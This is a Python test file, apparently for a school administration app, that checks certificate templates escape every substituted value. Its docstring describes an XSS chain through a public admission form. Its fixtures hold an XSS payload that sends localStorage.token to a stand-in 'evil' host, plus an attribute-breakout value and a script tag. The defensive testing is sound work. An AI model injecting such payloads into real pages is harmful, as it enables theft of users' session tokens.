"""A document escapes every value it prints, in the header, body and footer.

The reported chain: a name typed into the PUBLIC admission enquiry form becomes a
student's or guardian's name; ``doc_issue.render_parts`` rendered all three parts
with ``escape=False``; the portals showed the result in an unsandboxed iframe /
``document.write``; tokens live in localStorage. So ``<img src=x onerror=...>``
as a child's name ran in the office's and the family's session.

The template itself is the school's markup and is kept; only the substituted
values are data. These tests pin that split.
"""

from __future__ import annotations

import os
import sys
from pathlib import Path

_HERE = Path(__file__).resolve()
sys.path.insert(0, str(_HERE.parents[1]))
sys.path.insert(0, str(_HERE.parents[3] / "libs" / "py-common"))

os.environ.setdefault("DATABASE_URL", "postgresql+asyncpg://u:p@localhost/db")
os.environ.setdefault("JWT_SECRET_KEY", "test-secret-key-0123456789abcdef")
os.environ.setdefault("REDIS_URL", "redis://localhost:6379/0")

import pytest  # noqa: E402

from app import doc_defaults, doc_issue  # noqa: E402
from skolar_common.doc_render import document_html  # noqa: E402

EVIL = '<img src=x onerror="fetch(\'//evil/\'+localStorage.token)">'
EVIL_ATTR = '" onerror="alert(1)'

PARTS = {
    "header": '<div class="lh"><img src="{{school.logo_url}}">{{student.parent_name}}</div>',
    "body": "<p>This is to certify that <strong>{{student.name}}</strong>, child of "
            "{{student.father_name}}.</p>",
    "footer": "<span>{{student.guardian_phone}}</span>",
    "watermark": "<b>COPY</b>",
    "styles": "",
}


def _context():
    return {
        "school": {"name": "Green Valley", "logo_url": EVIL_ATTR},
        "student": {"name": EVIL, "father_name": EVIL, "parent_name": EVIL,
                    "guardian_phone": "<script>steal()</script>"},
        "document": {}, "session": {},
    }


def test_no_part_lets_a_value_become_markup():
    out = doc_issue.render_parts("bonafide", PARTS, _context(), title="Bonafide").html
    assert "<img src=x" not in out
    assert "onerror=\"fetch" not in out
    assert "<script>steal()" not in out
    assert "&lt;img src=x onerror=" in out          # printed as text
    assert "&lt;script&gt;steal()" in out
    # An attribute value cannot be broken out of.
    assert 'onerror="alert(1)' not in out
    assert '<img src="&quot; onerror=&quot;alert(1)">' in out


def test_the_schools_own_markup_is_kept():
    out = doc_issue.render_parts("bonafide", PARTS, _context(), title="Bonafide").html
    assert '<div class="lh">' in out and "<strong>" in out and "<span>" in out


def test_the_watermark_is_text():
    out = document_html(title="t", watermark='<img src=x onerror="x()">')
    assert '<img src=x onerror="x()">' not in out
    assert "&lt;img" in out


@pytest.mark.parametrize("doc_type", sorted(doc_defaults._BODY))
def test_every_default_template_escapes_a_hostile_name(doc_type):
    parts = doc_defaults.default_template(doc_type)
    out = doc_issue.render_parts(doc_type, parts, _context(), title=doc_type).html
    assert "<img src=x" not in out and "<script>steal()" not in out
    assert 'onerror="alert(1)' not in out
